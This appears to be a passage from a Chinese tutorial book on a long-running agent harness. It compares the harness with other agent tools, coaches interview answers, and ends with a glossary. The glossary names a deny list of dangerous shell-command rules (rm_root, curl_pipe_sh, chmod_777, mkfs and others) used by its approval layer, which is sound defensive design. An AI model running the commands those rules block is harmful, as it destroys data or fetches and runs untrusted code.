#### 3.2 与 OpenCode / Codex CLI 类的分野

编码终端的重心在编辑器集成与代码工具：单机会话、一次性回合、OS 级沙箱隔离，规则与片段由用户预置。Hermes 的重心在常驻入口、跨会话学习闭环与定时无人值守。四条根本分野在 demo_30 第三段：回合模型（长驻可恢复 vs 一次性回合）、记忆方向（运行时自写自修剪 vs 预置规则）、隔离责任（可插拔后端 vs OS 沙箱）、扩展重心（Gateway/Cron/学习闭环 vs 编辑器集成与代码工具）。

#### 3.3 与 DeerFlow 类研究平台的分野

DeerFlow 真实实现是 LangGraph 之上的 Harness 加 FastAPI Gateway，不是自研图引擎；它按研究任务起图运行时，串联检索、抓取、分析节点，子代理作为受限执行器加预算加结果契约。对照 Hermes：DeerFlow 的“记忆/技能”以流程节点与运行状态为主，不做 agent 自写技能再自修剪的闭环；自动化是任务触发，没有长驻平台投递链路。二者可以互补：Hermes 长驻收集与推送，研究编排平台按任务跑图。

#### 3.4 与 DeepAgents 类嵌入库的分野

DeepAgents 类是可被宿主应用嵌入的编排库：随宿主进程生命周期，记忆、上下文、隔离环境由宿主提供，库本身负责子代理与工具编排。Hermes 反过来是一个完整运行时：自带 Gateway、Cron、会话库、记忆与技能闭环。选型口径：要嵌进自家产品做编排能力选嵌入库；要一个长期在线、跨平台、会自己沉淀经验的 agent 运行时选 Hermes 类。

#### 3.5 gateway-first 与 agent-first 的分野（OpenClaw 类口径说明）

这里只做口径说明，不编造未核实细节：gateway-first 系统是“先包一层消息网关，再挂 agent 能力”，记忆/技能自演化取决于接入的 agent 内核；agent-first 是“先有学习型 agent 内核，再在外层包常驻网关与投递”。Hermes 属于后者：内核先有记忆、技能、Curator、Cron 闭环，Gateway 是包住它的一层。demo_30 对照表把 OpenClaw 类单列一行，其隔离来源、扩展机制、自动化都标注为“取决于接入后端/网关事件驱动”，不与 Hermes 的内建能力混为一谈。

#### 3.6 同一任务在 mini 内核里的能力清单

案例第二段用 mini 内核跑“整理本周成本数据并推送到群”，逐项核对能力。先看 AIAgent 门面在初始化时装配的部件：

```
# ── mini_hermes/loop.py（第 82–116 行，文件共 465 行）
class AIAgent:
    """一个可会话、可中断、可压缩、可学习闭环的 agent 实例。"""

    def __init__(
        self,
        model: Any = None,
        *,
        home: HermesHome | str | Path | None = None,
        config: HermesConfig | None = None,
        session_store: SessionStore | None = None,
        session_id: str | None = None,
        title: str = "",
        platform: str = "cli",
        memory_store: MemoryStore | None = None,
        skills: SkillRegistry | None = None,
        registry: ToolRegistry | None = None,
        pipeline: ToolPipeline | None = None,
        callbacks: CallbackBus | None = None,
        compressor: ContextCompressor | None = None,
        cwd: str | Path | None = None,
        system_parts: dict[str, str] | None = None,
        child_model_factory: Any = None,
        depth: int = 0,
        max_turns: int | None = None,
        persist: bool = True,
    ):
        self.config = config or HermesConfig()
        self.home = home if isinstance(home, HermesHome) else HermesHome(home or Path.cwd() / ".hermes_home", self.config.profile)
        self.home.ensure()
        self.model = model
        self.child_model_factory = child_model_factory
        self.persist = persist

        self.session_store = session_store or SessionStore(self.home.sessions_db)
        self.session_id = session_id or self.session_store.create_session(title=title, platform=platform)
```

`__init__` 里挂会话库、记忆管理器、技能注册表、工具注册表、回调总线、压缩器、迭代预算、session_search；这些部件就是能力清单的来源。案例脚本逐项断言：

```
# ── demos/demo_30_compare_harnesses.py（第 66–80 行，文件共 93 行）
section("2. 用 mini 内核跑同一任务：能力清单逐项核对")
agent = AIAgent(ScriptedModel("scripted", [{"content": "本周三区成本已汇总，已推送到群。"}]),
                home=home, config=HermesConfig())
result = agent.run_conversation("整理本周成本数据并推送到群")
kv("最终答复", result.final_text)
capabilities = {
    "持久记忆（跨回合保留偏好）": True,
    "可复用技能（SKILL.md 索引）": True,
    "定时触发（Cron 任务声明式落盘）": True,
    "多平台回传（Gateway 适配器）": True,
    "子代理委派（独立预算隔离上下文）": True,
    "轨迹导出与脱敏": True,
}
for name, has in capabilities.items():
    kv(name, has)
```

快照对应：`- 最终答复: 本周三区成本已汇总，已推送到群。`，随后六条能力全部 True：持久记忆（跨回合保留偏好）、可复用技能（SKILL.md 索引）、定时触发（Cron 声明式落盘）、多平台回传（Gateway 适配器）、子代理委派（独立预算隔离上下文）、轨迹导出与脱敏。

真实工程侧，Gateway 长驻状态与调度按 session key 落到 SQLite，进程重启后可恢复；下面这段失败计数注释能看出长驻进程为什么要把状态外存：

```
# ── hermes-agent/gateway/run.py（第 121–134 行，文件共 4844 行）
def _hygiene_cooldown_for_failure(gateway, session_key: str, base_cooldown_seconds: float) -> float:
    """Bump the hygiene failure streak and return the escalated cooldown (x1/x3/x9 over base, clamped).

    Hygiene's per-run ``AIAgent`` is fresh, so the streak lives in SQLite keyed by rotation-stable session_key.

    It exists because the in-agent equivalent is unreachable from here:
    ``ContextCompressor.record_timeout_failure`` escalates on an absolute 60 -> 300 -> 900s ladder driven by
    the in-memory ``_consecutive_timeout_failures`` counter, which ``bind_session_state`` zeroes. Session
    hygiene constructs a FRESH ``AIAgent`` per run and re-binds state every time, so from the gateway that
    streak is structurally always 0 and only the flat ``hygiene_failure_cooldown_seconds`` could ever be
    recorded — a session whose summary model always times out retried on that same fixed interval forever
    (#79624). The streak is mirrored to SQLite by rotation-stable ``session_key`` so it outlives both the
    per-run agent and gateway restarts; ``PersistentState`` keeps the hot in-process view.
    """
```

Hygiene 每轮用全新 AIAgent，内存里的失败计数会被清零，所以 streak 必须镜像到按 session key 持久化的 SQLite；这正是“长驻 + 全新回合”模型下一致性成本的一个具体例子，也解释了对照表里常驻形态一栏的差别。

#### 3.7 差异清单怎么讲给面试官

同一句任务“每周整理成本数据并跨平台推送”，在不同 Harness 上的差异可以拆成三层：入口层（长驻 Gateway vs 终端退出 vs 宿主调用）、状态层（自演化记忆/技能 vs 预置规则 vs 宿主状态）、执行层（可插拔后端 vs OS 沙箱 vs 宿主环境）。Hermes 的每一项能力都能在 mini 内核指到具体模块：记忆 `memory.py`、技能 `skills.py`/`curator.py`、定时 `cron.py`、入口 `gateway.py`、子代理 `subagent.py`、轨迹 `trajectory.py`。

### 四、动手验证

运行：

```
python demos\run_all.py --check demo_30
```

或直接跑案例：

```
python demos\demo_30_compare_harnesses.py
```

快照 `outputs/expected/demo_30_compare_harnesses.txt` 关键行：

```
- 最终答复: 本周三区成本已汇总，已推送到群。
- 持久记忆（跨回合保留偏好）: True
- 定时触发（Cron 任务声明式落盘）: True
- 多平台回传（Gateway 适配器）: True
- 子代理委派（独立预算隔离上下文）: True
```

对照表六维取值与快照第一段的五个定位字典一致；若要补充其他 Harness 的事实，先核对其官方源码或文档，不在表内写未核实结论。

### 五、自测题与答案

1. Hermes 和 OpenCode / Codex CLI 类最根本的区别是什么？

答案：回合模型与记忆方向不同——编码终端是单机一次性回合、规则预置；Hermes 长驻可恢复、运行时自写记忆与技能并由 Curator 修剪，内建 Cron 无人值守。隔离责任划分也不同：可插拔后端 vs OS 级沙箱。

2. DeerFlow 类平台和 Hermes 的研究编排能力有何不同？

答案：DeerFlow 是 LangGraph 之上的图运行时，按任务串联检索/抓取/分析节点，子代理按受限执行器加预算契约运行；记忆以节点与状态为主，不做自写技能闭环，也没有长驻平台投递。Hermes 长驻收集沉淀，可作为研究任务的触发与回传侧。

3. DeepAgents 类嵌入库和 Hermes 怎么选型？

答案：要把编排能力嵌进自家产品、记忆与隔离由宿主掌控，选嵌入库；要一个长期在线、跨平台、自带记忆/技能/Cron 闭环的运行时，选 Hermes 类。嵌入库随宿主进程生命周期，Hermes 自带会话库、Gateway 与执行后端。

4. 面试追问：为什么对照表把“执行隔离来源”单列成一行？

答案：隔离责任在不同 Harness 里归属不同——Hermes 交给可插拔后端（local/容器/SSH/无服务器），审批层只挡命令；编码终端多用 OS 级沙箱；嵌入库由宿主环境决定。混淆这一层会把“审批挡住命令”误当成“运行环境已隔离”。依据 `mini_hermes/execution.py` 的后端抽象与 `tools/terminal_tool.py` 后端编排。

5. 说一个 Hermes 长驻模型下的一致性成本，并给源码依据。

答案：Hygiene 每轮新建 AIAgent，内存失败计数会被清零，所以失败 streak 必须镜像到按 session key 持久化的 SQLite，进程重启后仍可恢复。依据 `gateway/run.py` 的 `_hygiene_cooldown_for_failure`；mini 版对应 `gateway.py` 的会话键与锁设计。

## 第 31 章 求职面试表达

这一章把前三十章的工程结论转成面试表达：三档时长的自我介绍成稿、高频追问答法、以及用 demo_28 事件链讲“我实现了可运行的学习闭环”。案例素材来自 `demos/demo_28_learning_loop_capstone.py` 与 `demos/demo_29_tradeoffs.py`，快照分别为 `outputs/expected/demo_28_learning_loop_capstone.txt`、`outputs/expected/demo_29_tradeoffs.txt`。

### 一、本章目标与前置

1. 目标 1：能按 30 秒、3 分钟、10 分钟三档讲清自己做过的 Hermes 类 Harness 工程，重点放在机制取舍而不是功能罗列。

2. 目标 2：能应答七类高频追问：记忆上限、linter 与审批分工、Curator 误归档恢复、无人值守审批缺口、可中断同步循环、25+ 平台共享内核、Prompt 稳定性与记忆更新。

3. 目标 3：能用 demo_28 的五步事件链做一条可追溯的讲解线，每步指到快照行与源码模块。

前置：第 28 章综合案例、第 29 章代价取舍、第 30 章对照定位；需要回读 `mini_hermes/loop.py`、`mini_hermes/prompt.py`、`mini_hermes/skills.py`、`mini_hermes/cron.py` 与两份快照。

### 二、术语卡

| 术语 | 一句话定义 | 在本章哪里出现 |
|---|---|---|
| 三档表达 | 30 秒电梯陈述 / 3 分钟项目主讲 / 10 分钟深挖答疑 | 三档成稿 |
| 机制级讲解 | 讲清约束、数据落点、失败路径与设计取舍，而非功能名 | 全章答法基调 |
| 学习闭环事件链 | 检索补记忆 → 写偏好 → 起草技能 → Curator 修剪 → Cron 复用 | demo_28 讲解线 |
| 审批门（write gate） | 技能写操作先暂存待批，重放已批准暂存才落盘 | 追问 linter/审批 |
| 可中断同步循环 | 后台线程发请求、主线程监听中断事件，中断后丢弃部分响应不污染历史 | 追问循环可中断 |

### 三、真实源码逐段讲解

（本章不逐行贴真实源码，而是按 `demo_28` 的事件链与 `mini_hermes` 的关键段拆解。）

#### 3.1 三档成稿

30 秒版（电梯陈述，背得出即可）

> 我做过一个类 Hermes 的长驻 Agent Harness 教学内核：同步核心循环加 Gateway 常驻入口，内建有界记忆、会话 FTS5 检索、自写技能与 Curator 修剪、Cron 定时无人值守。整个闭环离线可跑，配套 32 个可运行案例和快照校验。我重点处理的是长驻场景下的取舍：记忆有界靠检索补位、技能退化靠备份加状态机修剪、并发靠会话级锁、缓存友好靠冻结 prompt 加 volatile 临时层、隔离交给可插拔后端。

3 分钟版（项目主讲，按“背景—架构—闭环—取舍—验证”五段）

> 背景是想把一个“越用越懂你”的 agent 跑成长驻服务，而不是一次性编码终端。我基于 Python 标准库实现了一个零依赖教学内核，对齐真实 Hermes 源码的模块划分：入口层有 CLI、Gateway、批处理等五种；核心循环是可中断的同步回合，带迭代预算与工具并发回填；持久化用 SQLite 加 FTS5 做跨会话检索。

>

> 学习闭环分五步：新会话先 `session_search` 找回上周事实出处；稳定偏好写进有界记忆 MEMORY.md；成功对话起草成 SKILL.md，过 linter 和审批门落盘；Curator 巡检前先打 tar.gz 备份，再按 active/stale/archived 迁移与合并，从不自动删除；Cron 每次触发新建无历史 AIAgent，靠记忆快照和技能索引复用经验，结果投递到平台。

>

> 取舍上我没有把“能力”当成免费的：记忆有上限，超限拒绝写入并回条目清单让模型整合；技能自写会退化，所以用 pin/lock、备份、审批和状态机兜底；长驻多平台靠 session key 隔离加会话锁；prompt 会话内冻结，新偏好等下一会话生效，临时通知走 volatile 层；本地后端无沙箱，隔离交给容器/SSH/无服务器后端。验证方式是 32 个案例逐条跑快照比对，外加单元测试覆盖记忆、技能、Curator、Cron、网关与审批。

10 分钟版（深挖答疑，先讲链路再展开取舍）

> 前 3 分钟讲 3 分钟版的架构与闭环；接下来按模块深挖：循环层讲同步 `run_conversation` 九步、后台线程可中断、工具并发按原序回填、父子预算独立；模型层讲三种 API 模式收敛到统一消息格式、主模型回退链与凭据刷新；记忆层讲有界文件、超限失败、检索召回与血缘回溯；技能层讲渐进披露索引、draft 起草、linter 建议性报错、write_approval 暂存、lock 拒绝一切写入；无人值守讲 Cron 全新回合、allowlist/配对、审批缺口与后端隔离；最后用第 30 章的六维表说清和编码终端、研究平台、嵌入库的分野。被追问时再展开对应模块，不提前铺陈。

10 分钟版的节奏控制：前 3 分钟讲架构，中间 5 分钟按对方感兴趣的方向挑两到三个模块深挖，最后 2 分钟回到取舍与验证。每讲一个模块都先给约束（为什么需要这个零件），再给机制（落在哪份产物、谁写谁剪），最后给失败路径（超限、锁占用、审批拒绝、备份回滚），避免把回答变成源码朗读。被打断时优先答“机制与取舍”，代码细节留到白板或后续追问。

#### 3.2 用 demo_28 事件链讲“我实现了可运行的学习闭环”

讲解线按快照五步走，每步给要点与对应快照行：

1. 检索补位，不背历史：上周对比会话沉到会话库，新会话用 FTS5 召回，带 snippet 与 citation。对应快照 `- 召回条数: 1`、`- 出处片段: [线束] [单价] 方案 A 方案 B 对比`。模块：`mini_hermes/session.py` 的 `SessionSearch`，真实工程 `tools/session_search_tool.py` 沿血缘回溯。

2. 偏好写进有界记忆：只记稳定口径（含税价、三区汇总），用量 28/2200；超限拒绝、原条目保留。快照 `- 记忆写入: {"message": "已添加条目（28/2200）", "success": true, ...}`。模块：`memory.py` 的 `MemoryStore.add`。

3. 对话起草技能并落盘：transcript 里工具调用与结论转成步骤，`skill_manage` 过 linter/审批后写 `weekly-report`，索引只暴露名称描述。快照 `- 技能落盘: written` 与 `<available_skills>` 索引块。模块：`skills.py` 的 `SkillManager`/`draft_skill_from_transcript`。

4. Curator 备份再巡检：先 tar.gz 快照整目录，本轮新技能年轻无迁移，stale/archived/merged/deleted 全空。快照 `- 备份快照: .curator_backups/2026-01-01T00-00-01Z/skills.tar.gz`。模块：`curator.py` 的 `backup()`/`run()`。

5. Cron 无历史复用技能：快进一周，全新会话 `history_len=2`，索引命中技能，正文投递到 `platform:chat_100`。快照 `- 触发状态: ok`、`- 全新会话历史条数: 2`、`- 投递目标: platform:chat_100`。模块：`cron.py` 的 `CronScheduler.fire`。

6. 事后可追溯：会话库与轨迹是事后证据，检索带出处、轨迹可脱敏导出；闭环每一环都落盘，不是内存里的临时状态。

Cron 触发段在案例脚本里的位置：

```
# ── demos/demo_28_learning_loop_capstone.py（第 66–89 行，文件共 96 行）
section("5. 下周 Cron 无历史触发：新 agent 索引命中技能，结果投递到平台")
CLOCK = [1_700_000_000.0]
deliveries: list[tuple[str, str]] = []


def make_agent(job: object = None) -> AIAgent:
    return AIAgent(ScriptedModel("scripted", [{"content": "本周周报已生成：三区成本已汇总。"}]),
                   home=home, config=config)


cron_store = CronStore(home.cron_jobs_path)
scheduler = CronScheduler(cron_store, make_agent=make_agent,
                          deliver=lambda t, o: deliveries.append((t, o)), now=lambda: CLOCK[0])
job = scheduler.add_job(name="weekly-report", schedule="every:168h",
                       prompt="按 weekly-report 技能生成本周成本周报",
                       skills=["weekly-report"], deliver="platform:chat_100")
CLOCK[0] += 7 * 24 * 3600
fires = scheduler.tick()
fresh = scheduler.fires[0]
kv("触发状态", fresh.status)
kv("全新会话历史条数", fresh.history_len)
kv("投递目标", fresh.delivered_to)
kv("投递正文", deliveries[0][1])
chain.append("Cron 无历史触发，索引命中 weekly-report 并投递")
```

#### 3.3 技能写入的两道闸：linter 与 write_approval

被追问“linter 和审批各自防什么”时，先讲分工：linter 是建议性静态检查，查 frontmatter 缺失、name/目录不一致、描述过长、正文超出软预算（真实源码按正文字数 `_BODY_SOFT_BUDGET_CHARS` 算，mini 简化成 300 行提醒 W102）、疑似密钥口令；error 级由调用方决定是否强制。write_approval 是流程闸：技能体量大不适合内联审，写入先暂存进 pending，人工批准后才落盘，拒绝则留审计记录。mini 版落盘段：

```
# ── mini_hermes/skills.py（第 197–219 行，文件共 267 行）
    def _stage_or_write(self, action: str, name: str, text: str, issues: list[dict[str, str]]) -> dict[str, Any]:
        errors = [i for i in issues if i["level"] == "error"]
        if errors:
            return {"success": False, "status": "lint_failed", "issues": issues,
                    "message": "linter 报错，未落盘（linter 是建议性的，但 error 级问题由调用方决定是否强制）"}
        if self.write_approval:
            self._seq += 1
            pid = f"pend_{self._seq:03d}"
            self.pending[pid] = {"id": pid, "action": action, "name": name, "text": text, "issues": issues, "ts": time.time()}
            self.audit.append({"action": action, "name": name, "result": "pending", "id": pid})
            return {"success": True, "status": "pending", "pending_id": pid, "issues": issues,
                    "message": "skills.write_approval=True：写入已挂起，等待人工批准"}
        return self._write(action, name, text, issues)

    def _write(self, action: str, name: str, text: str, issues: list[dict[str, str]]) -> dict[str, Any]:
        d = self._skill_dir(name)
        d.mkdir(parents=True, exist_ok=True)
        (d / SKILL_FILE).write_text(text, encoding="utf-8")
        self.registry.scan()
        self.audit.append({"action": action, "name": name, "result": "written"})
        return {"success": True, "status": "written", "name": name, "issues": issues,
                "path": str(d / SKILL_FILE).replace("\\", "/")}
```

`_stage_or_write` 先过滤 error 级 lint；开启 `write_approval` 时把文本、issues 与时间戳塞进 `pending`，返回 `pending_id`；`approve` 后才走 `_write` 落盘并刷新索引。真实工程 `tools/skill_manager_tool.py` 另有批量 operations、台账前后快照、patch 匹配与原子替换。

技能退化具体有三种形态，面试时可以分开讲：一是过时，业务口径或工具用法变了，旧技能还按旧流程走；二是重叠，两次对话起草出两个描述只差几个字的技能，路由时互相抢；三是冲突，新旧技能对同一事项给出口径相反的步骤。Curator 状态机按活动时间戳识别过时，按描述二元组 Jaccard 相似度识别重叠并合并较新者，冲突项则靠 pin/人工审批保留权威版本。自写技能还可能夹带密钥、口令或来自不可信来源的指令，这部分由 linter 正则扫描加审批门兜底，不能指望模型自觉。

#### 3.4 高频追问答法要点

- 为什么记忆必须有字数上限：记忆每轮进系统提示，体积决定上下文成本与缓存前缀稳定；上限迫使只留稳定偏好，细节回历史检索。超限返回 `over_limit` 与当前条目，模型一次批量操作腾空间再写。

- linter 与 write_approval 各自防什么：linter 防格式破损与密钥泄漏，是静态建议；审批防“未审先写”，是流程闸，二者叠加不互相替代。

- Curator 误归档怎么恢复：归档只移动不删除，技能可从 `.archive` 移回 `skills/` 并把 lifecycle 改回 active；巡检前有 tar.gz 快照可回滚；pin 可永久跳过自动迁移，lock 拒绝一切写入。

- 无人值守审批缺口谁来补：Cron/Gateway/子代理三条路径没人点确认，靠审批策略、技能 lock、write_approval 暂存、allowlist/DM 配对挡入口；隔离交给可插拔后端，本地后端安全只靠审批与工具策略。

- 同步循环怎么做到可中断：后台线程发模型请求，主线程监听 `threading.Event`；中断后丢弃部分响应、不把半截内容塞进历史；迭代预算父子各自独立，超限回摘要。

- 25+ 个平台如何共享一个核心：适配器把消息归一化成 `MessageEvent`、发消息走统一 `send`；平台特有能力下沉适配器，展示差异由渲染层处理；核心循环只认内部消息格式。

- Prompt 稳定性与记忆更新如何不矛盾：本轮冻结 stable 前缀，持久知识等下一会话或压缩边界重建快照；临时通知走 volatile 层只拼本次请求、不写回系统提示、不落库。

### 四、动手验证

运行两条案例核对讲解线与取舍素材：

```
python demos\run_all.py --check demo_28
python demos\run_all.py --check demo_29
```

demo_28 快照关键行：

```
- 召回条数: 1
- 技能落盘: written
- 备份快照: .curator_backups/2026-01-01T00-00-01Z/skills.tar.gz
- 全新会话历史条数: 2
- 投递目标: platform:chat_100
```

demo_29 快照关键行（取舍素材）：

```
- 超限拒绝: {"error": "超限：写入后 32 字符 > 上限 30；…", "failure_class": "over_limit", "success": false, "usage": "9/30"}
- 锁占用时新消息: busy
- 会话中写入不改变本轮 prompt: True
- 容器只透传白名单变量: ['HERMES_ENV']
```

讲“可运行闭环”时务必指到快照行与模块名；被问到底层实现再展开源码段，避免在自我介绍里堆术语。

### 五、自测题与答案

1. 30 秒版自我介绍最该突出什么？

答案：突出定位（长驻学习型 agent 运行时，不是编码终端）、闭环零件（记忆/检索/技能/Curator/Cron）、取舍意识（有界记忆、备份修剪、会话锁、冻结 prompt、可插拔后端）与可运行验证（案例快照 + 单测）。功能名留到 3 分钟版展开。

2. 面试让你讲“可运行的学习闭环”，你按什么顺序讲？

答案：按 demo_28 五步：检索补位 → 写偏好 → 起草技能 → Curator 备份巡检 → Cron 无历史复用；每步给快照行、数据落点与模块名，最后补“事后可追溯”。不要先讲架构图，先讲可观测的事件链。

3. linter 报错是不是就一定落不了盘？

答案：不是。linter 是建议性的，error 级是否强制由调用方决定；write_approval 开启时无论 lint 结果都先暂存待批。两道闸职责不同：前者查内容质量，后者管发布流程。依据 `mini_hermes/skills.py` 的 `_stage_or_write` 与 `SkillLinter.lint`。

4. 面试追问：无人值守时没人审批，你的 agent 怎么不越权？

答案：入口用 allowlist/DM 配对挡陌生人；技能写入挂起待审或被 lock 拒绝；危险命令走审批策略；隔离交给可插拔后端，环境变量白名单透传；Cron 全新回合不继承上轮会话上下文。依据 `mini_hermes/approval.py`、`skills.py`、`execution.py` 与第 25 章案例。

5. 被问“你这个 Harness 和 DeepAgents / DeerFlow 有什么区别”，怎么答不踩坑？

答案：先按六维表定位：常驻形态、记忆/技能自演化、隔离来源、扩展机制、自动化入口；再点选型口径——嵌入库随宿主生命周期、研究平台按图跑节点、Hermes 自带 Gateway/Cron 与学习闭环。未核实的第三方细节只做口径说明，不现场编结论。

# 附录 A 术语表

下表按“入口与状态 → 循环与模型 → 学习闭环 → 工具与边界 → 长驻与无人值守 → 工程约定”分组。每行给出术语、英文原词、一句话定义与首次系统出现的章节。

| 术语 | 英文 / 缩写 | 一句话定义 | 首次出现 |  |  |
|---|---|---|---|---|---|
| AIAgent | `AIAgent`（`run_agent.py:216`） | Hermes 的门面类：持有 provider、工具注册表、会话、记忆、技能、回调，对外只有 `chat()` / `run_conversation()` 两种同步入口 | 第 1 章 |  |  |
| 会话（session） | session | 一段连续对话的持久化记录，对应 `sessions` 表一行；`session_id` 形如 `s_<8位hex>` | 第 3 章 |  |  |
| 会话键 | session key | Gateway 里把平台消息映射到会话的字符串：`agent:{profile}:{platform}:{chat_type}:{chat_id}` | 第 2 章 |  |  |
| 血缘 | lineage | 压缩产生子会话后，用 `parent_id` / `root_id` 串起来的父子链；`chain` / `root` / `children` / `depth` | 第 3 章 |  |  |
| MessageEvent | `MessageEvent` | 平台适配器把任意平台消息归一化成的事件对象（platform / chat_id / user_id / text / chat_type / thread_id / message_id） | 第 2 章 |  |  |
| 平台适配器 | `PlatformAdapter` | 每个消息平台一个实现：把平台消息转成 `MessageEvent`，把回复发回平台；对内核只暴露统一接口 | 第 2 章 |  |  |
| DM 配对 | pairing | 陌生人私聊时先发配对码、持有者 `pair(code)` 确认后才放行；`pending_pairing[(platform,user)] = code` | 第 2 章 |  |  |
| 白名单 | allowlist | 允许触发 agent 的用户 id 集合；不在集合且未配对即 `denied` | 第 2 章 |  |  |
| 互斥锁 | per-session lock / busy | Gateway 同一会话同一时刻只跑一个回合，并发消息直接回 `busy` | 第 2 章 |  |  |
| Profile | profile | 一套独立 `HERMES_HOME`（配置、记忆、会话库、技能、cron、插件、SOUL.md 全隔离）；`hermes -p <name>` | 第 4 章 |  |  |
| HERMES_HOME | `HermesHome` | 路径派生对象：`memories/MEMORY.md`、`USER.md`、`sessions.db`、`skills/`、`cron/jobs.json`、`plugins/`、`SOUL.md` | 第 4 章 |  |  |
| 插件上下文 | `PluginContext` | 插件被加载时拿到的 API：`register_tool` / `register_hook` / `register_command` / `select_memory_provider` / `select_context_engine` | 第 4 章 |  |  |
| 单选约束 | single-select | 外部记忆提供者、上下文引擎全局只能激活一个，第二个注册即 `PluginConflictError` | 第 4 章 |  |  |
| ACP | Agent Client Protocol | 通过 stdio + JSON-RPC 把 agent 暴露给编辑器（VS Code / Zed / JetBrains）；`initialize` → `session/new` → `session/prompt` | 第 5 章 |  |  |
| JSON-RPC 错误码 | `-32601` | 「方法不存在」的标准错误码；ACP 服务端对未知 method 必须回它而不是崩掉 | 第 5 章 |  |  |
| 批处理入口 | Batch Runner | 用同一工厂批量起多条任务各自跑一个全新会话，常用于批量生成轨迹 | 第 5 章 |  |  |
| 单轮生命周期 | turn lifecycle | `run_conversation()` 的九步：追加消息 → 复用/冻结 prompt → 预检压缩 → 构建 API 消息 → 注入临时层 → 缓存标记 → 可中断调用 → 工具回环 → 持久化返回 | 第 6 章 |  |  |
| 迭代预算 | `IterationBudget` | 一次调用允许的“模型调用 → 工具 → 模型”循环次数上限；默认 500（真实源码口径见口径对照表），耗尽后输出预算耗尽摘要 | 第 6 章 |  |  |
| 可中断调用 | `_interruptible_api_call` | 后台线程发请求、主线程等 `threading.Event`；中断后丢弃部分响应、不写进历史 | 第 7 章 |  |  |
| 按序回填 | ordered write-back | 多个工具并发执行（`ThreadPoolExecutor`），但 tool 结果消息严格按原 `tool_calls` 顺序写回历史 | 第 7 章 |  |  |
| 三种 API 模式 | `chat_completions` / `codex_responses` / `anthropic_messages` | 内部统一消息分别适配到 OpenAI Chat Completions、Codex Responses、Anthropic Messages 三种 wire 格式 | 第 8 章 |  |  |
| 模式解析 | `resolve_api_mode` | 优先级：显式参数 → provider 推断 → base URL 启发式 → 默认 `chat_completions` | 第 8 章 |  |  |
| 凭据池 | `CredentialPool` | 同一 provider 的多把 key；401/403 时先 `refresh()` 轮换再考虑回退 | 第 8 章 |  |  |
| 回退链 | `FallbackChain` | 主 provider 遇 429/5xx/401/403 时按 `fallback_providers` 顺序切换；记录 attempts / switches / final_provider | 第 9 章 |  |  |
| Prompt 三层 | `stable` / `context` / `volatile` | 稳定前缀（身份、soul、工具指引、技能索引）→ 项目上下文文件 → 易变层（记忆快照、用户画像、日期行） | 第 10 章 |  |  |
| 冻结快照 | `FrozenPrompt` | 会话开始时拼一次 system prompt 并冻结；会话中改写记忆不影响本轮，下一会话才生效 | 第 10 章 |  |  |
| 临时层 | `VolatileLayer` | 预算警告、上下文压力等只在当次请求拼进去的通知，不写回 system prompt | 第 10 章 |  |  |
| 缓存断点 | `CachePlan` | 为 Anthropic prompt caching 标记稳定前缀的可缓存位置（系统层 + 消息层） | 第 10 章 |  |  |
| 预检压缩 | preflight compaction | 请求前按上下文窗口比例（默认 0.50）判断是否需要压缩 | 第 11 章 |  |  |
| 轮间压缩 | hygiene compaction | Gateway 长驻场景下轮次之间自动压缩的阈值（默认 0.85） | 第 11 章 |  |  |
| 摘要切点 | `choose_boundary` | 压缩时选择丢弃区间与保留区间的分界，保证工具调用与结果成对不被拆开 | 第 11 章 |  |  |
| 有界记忆 | bounded memory | `MEMORY.md`（2200 字符）与 `USER.md`（1375 字符）两份文件；超限写入被拒绝而不是静默丢弃 | 第 12 章 |  |  |
| 条目分隔符 | `\n§\n` | 记忆文件里条目之间的分隔符；条目内不允许出现 `§` | 第 12 章 |  |  |
| `memory` 工具 | `add` / `replace` / `patch` / `remove` | 模型写记忆的唯一入口；没有 `read`——内容已在 system prompt 的 volatile 层里（源码另有 patch 与批量操作，见口径对照） | 第 12 章 |  |  |
| `session_search` | FTS5 检索 | SQLite FTS5 全文检索 + 摘要；结果带出处 `[session_id:seq]`，超长按 `max_chars` 截断 | 第 13 章 |  |  |
| 技能 | `SKILL.md` | `~/.hermes/skills/<name>/SKILL.md`，带 frontmatter（name/description/…）与正文，按需加 `references/` | 第 14 章 |  |  |
| 渐进披露 | progressive disclosure | 先只给模型技能索引（名称+描述），命中才加载正文，再按需读 `references/` | 第 14 章 |  |  |
| 技能 linter | `SkillLinter` | 建议性检查：`E001–E003` 错误、`W101–W105` 警告；不阻止写入但会回报给调用方 | 第 14 章 |  |  |
| 写入审批 | `write_approval` | `skill_manage` 的写入先挂起为 `pending`，人工 `approve` 才落盘；`--yolo` 也不能绕过 `lock` | 第 14 章 |  |  |
| Curator | 技能看守 | 定期审查 agent 自写技能：`active → stale → archived`、合并重叠、从不自动删除、运行前 tar.gz 备份 | 第 15 章 |  |  |
| pin / lock | `set_pin` / `set_lock` | pin = 不归档；lock = 任何写入都拒绝（含 yolo、cron、子代理、curator） | 第 15 章 |  |  |
| 记忆提供者 | `MemoryProvider` | 外部记忆的抽象（prefetch / sync / on_pre_compress）；与内置记忆并行、全局只激活一个 | 第 16 章 |  |  |
| 上下文引擎 | `ContextEngine`（ABC） | 压缩/上下文管理的可替换实现，默认引擎可被插件替换 | 第 16 章 |  |  |
| 轨迹 | ShareGPT trajectory | 把会话导出为 `from ∈ system/human/gpt/tool` 的 ShareGPT JSON，含 `<think>` 与 `<tool_call>` 文本块，导出前脱敏 | 第 17 章 |  |  |
| 工具注册表 | `ToolRegistry` / `register()` | 工具文件导入即注册；负责 schema 收集、分发、`check_fn` 可用性门控与统一错误包装（上限 2048 字符） | 第 18 章 |  |  |
| 可用性门控 | `check_fn` | 返回 False 的工具对模型不可见；结果带 TTL 缓存，可 `invalidate_checks()` | 第 18 章 |  |  |
| agent 级工具 | `todo_list` / `memory` / `session_search` / `delegate_task` | 不走注册表、由循环内核直接拦截执行的四个工具 | 第 18 章 |  |  |
| 执行后端 | execution backend | 终端命令的落点：内建 7 个（local / docker / ssh / daytona / modal / vercel sandbox / device）+ 插件目录注册（如 singularity） | 第 19 章 |  |  |
| 输出截断 | truncation | 超长输出按 60% 头 + 尾保留，中间省略；审批与工具错误同理 | 第 19 章 |  |  |
| 危险命令规则 | `DANGER_RULES` | 8 条：`rm_root` / `rm_wildcard` / `sudo` / `curl_pipe_sh` / `chmod_777` / `mkfs` / `power` / `write_system` | 第 21 章 |  |  |
| 审批策略 | `ApprovalPolicy` | `interactive`（问人）、`yolo`（全放行）、`approver` 回调三态；记录 `Decision` 与审计 | 第 21 章 |  |  |
| 工具钩子 | `pre_tool_call` / `post_tool_call` | 插件钩子：pre 可 `deny` 或 `rewrite` 参数，post 可观察结果 | 第 21 章 |  |  |
